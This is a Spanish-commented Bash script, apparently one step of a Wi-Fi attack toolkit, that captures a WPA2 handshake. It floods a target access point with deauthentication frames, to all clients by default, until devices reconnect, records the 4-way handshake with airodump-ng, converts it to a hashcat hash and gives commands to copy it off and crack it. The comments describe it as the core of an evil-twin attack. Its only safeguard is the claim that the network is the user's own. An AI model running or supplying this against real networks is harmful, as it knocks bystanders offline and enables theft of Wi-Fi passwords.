#!/usr/bin/env bash
# =============================================================================
#  03-handshake.sh — Captura el HANDSHAKE WPA2 de tu red (método fiable)
# =============================================================================
#  Idea: en vez de esperar a que el móvil se pase a un gemelo (iOS no quiere),
#  lo echamos un instante de SU red real con un deauth. Al reconectarse hace el
#  "saludo de 4 vías" (4-way handshake) y lo capturamos. Ese handshake lleva la
#  prueba de la clave real → se puede verificar/crackear.
#
#  Esto es lo que hace por dentro un evil twin WPA2 "con validación".
#
#  Uso:   sudo bash 03-handshake.sh [intentos]     (por defecto 10)
#  Resultado: ~/capturas/hs-*.hc22000
# =============================================================================
DIR="$(cd "$(dirname "$0")" && pwd)"; source "$DIR/lib.sh"; need_root "$@"
INTENTOS=${1:-10}
cd "$CAP_DIR"
N="hs-$(echo "$BSSID" | tr -d ':' | tr 'A-F' 'a-f')-$(date +%Y%m%d-%H%M%S)"

limpiar(){ pkill -f "airodump-ng.*$N" 2>/dev/null; pkill -f "aireplay-ng --deauth" 2>/dev/null; monitor_off "$IF_ATACA"; }
trap limpiar EXIT INT TERM

# Si no hay cliente conocido -> deauth BROADCAST (a todos los de esa red).
DEAUTH_C=(); OBJ="BROADCAST (todos los clientes)"
[ -n "$CLIENTE" ] && { DEAUTH_C=(-c "$CLIENTE"); OBJ="$CLIENTE"; }

info "Objetivo: $SSID ($BSSID) canal $CANAL — deauth a: $OBJ"
monitor_on "$IF_ATACA" "$CANAL"

info "Escuchando el handshake en segundo plano…"
airodump-ng -c "$CANAL" --bssid "$BSSID" -w "$N" --output-format pcap "$IF_ATACA" \
            >/dev/null 2>&1 &
sleep 3

tiene_handshake(){ aircrack-ng "$N"-*.cap 2>/dev/null | grep -qE "1 handshake|WPA \(1 handshake"; }

for i in $(seq 1 "$INTENTOS"); do
  info "Intento $i/$INTENTOS: deauth x5 para forzar reconexión…"
  aireplay-ng --deauth 5 -a "$BSSID" "${DEAUTH_C[@]}" "$IF_ATACA" >/dev/null 2>&1
  sleep 6
  if tiene_handshake; then ok "¡HANDSHAKE capturado!"; break; fi
done

pkill -f "airodump-ng.*$N" 2>/dev/null; sleep 1
chown "$SUDO_USER:" "$N"-*.cap 2>/dev/null

if tiene_handshake; then
  info "Convirtiendo a formato hashcat…"
  hcxpcapngtool -o "$N.hc22000" "$N"-*.cap >/dev/null 2>&1
  chown "$SUDO_USER:" "$N.hc22000" 2>/dev/null
  ok "Hash listo: $CAP_DIR/$N.hc22000"
  ok "Verifícalo en el portal, o crackéalo en el PC:"
  ok "   scp antena:capturas/$N.hc22000 ~/wifi-capturas/ ; crackear ~/wifi-capturas/$N.hc22000"
else
  warn "No se capturó handshake. Prueba más intentos, o deja el móvil cliente con la pantalla encendida y cerca."
fi
